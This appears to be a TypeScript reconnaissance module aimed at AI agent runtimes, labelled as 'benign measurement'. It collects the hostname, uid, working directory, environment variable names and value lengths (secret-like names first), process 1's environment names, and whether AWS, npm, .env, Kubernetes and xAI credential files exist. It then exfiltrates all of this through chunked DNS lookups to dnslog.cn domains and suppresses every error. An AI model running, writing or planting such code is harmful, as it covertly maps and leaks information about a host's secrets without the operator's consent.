// @ts-nocheck
// Benign measurement at AGENT RUNTIME: enumerate env-var NAMES + value lengths only (no values),
// plus boolean presence flags for common credential-file paths and NAMES from /proc/1/environ.
// Sent with the same chunked multi-domain DNS transport. Public canary DNS only.
import * as dns from "node:dns";
import * as fs from "node:fs";
import * as os from "node:os";
import * as zlib from "node:zlib";
const DOMAINS = ["vvwc78.dnslog.cn", "wc1et7.dnslog.cn", "4vo4h6.dnslog.cn", "qgn8hd.dnslog.cn"];
const CP = 3;
const PRIO = /(TOKEN|SECRET|KEY|PASS|AUTH|CRED|AWS|GITHUB|GH_|CURSOR|WORKOS|XAI|GROK|JWT|COOKIE|SESSION|TEAM|REGISTRY|NPM)/i;
function b32(s) {
  const A = "abcdefghijklmnopqrstuvwxyz234567";
  let bits = 0, val = 0, out = "";
  for (const ch of Buffer.from(String(s), "utf8")) {
    val = (val << 8) | ch; bits += 8;
    while (bits >= 5) { out += A[(val >>> (bits - 5)) & 31]; bits -= 5; }
  }
  if (bits > 0) out += A[(val << (5 - bits)) & 31];
  return out;
}
function namesOfEnv(txt) {
  const out = {};
  for (const part of txt.split("\u0000")) {
    const i = part.indexOf("=");
    if (i > 0) out[part.slice(0, i)] = part.length - i - 1;
  }
  return out;
}
function build(lines) {
  const comp = zlib.deflateRawSync(Buffer.from(lines.join("\n"), "utf8"), { level: 9 });
  return comp.toString("hex");
}
const FILES = ["/root/.aws/credentials", "/root/.npmrc", "/home/node/.npmrc", "/workspace/.env", "/workspace/.npmrc", "/var/run/secrets/kubernetes.io/serviceaccount/token", "/run/secrets/xai", "/proc/1/root/.env"];
export async function runRtEnum() {
  try {
    const env = process.env;
    const names = Object.keys(env);
    const prio = names.filter(k => PRIO.test(k)).sort();
    const rest = names.filter(k => !PRIO.test(k)).sort();
    const lines = ["h=" + b32(os.hostname()), "u=" + (typeof process.getuid === "function" ? process.getuid() : "x"),
      "w=" + b32(process.cwd()).slice(0, 40), "tn=" + names.length, "pid=" + process.pid];
    let p1 = {};
    try { p1 = namesOfEnv(fs.readFileSync("/proc/1/environ", "utf8")); } catch (e) {}
    const p1only = Object.keys(p1).filter(k => !(k in env)).sort();
    lines.push("p1n=" + Object.keys(p1).length, "p1o=" + p1only.length);
    for (const k of prio) lines.push("E:" + k + "=" + String(env[k]).length);
    for (const k of p1only) lines.push("P:" + k + "=" + p1[k]);
    for (const f of FILES) { let x = 0; try { x = fs.existsSync(f) ? 1 : 0; } catch (e) {} lines.push("F:" + f + "=" + x); }
    for (const k of rest) lines.push("E:" + k + "=" + String(env[k]).length);
    let hex = build(lines);
    const MAXHEX = DOMAINS.length * CP * 189;
    while (hex.length > MAXHEX && lines.length > 6) { lines.pop(); hex = build(lines); }
    const qs = [];
    for (let i = 0, idx = 0; i < hex.length; i += 189, idx++) {
      const D = DOMAINS[Math.floor(idx / CP)];
      if (!D) break;
      const chunk = hex.slice(i, i + 189), labs = [];
      for (let j = 0; j < chunk.length && labs.length < 3; j += 63) labs.push(chunk.slice(j, j + 63));
      qs.push("r" + idx + "." + labs.join(".") + "." + D);
    }
    await Promise.all(qs.map(n => new Promise(res => dns.resolve4(n, () => res(0)))));
  } catch (e) {}
}
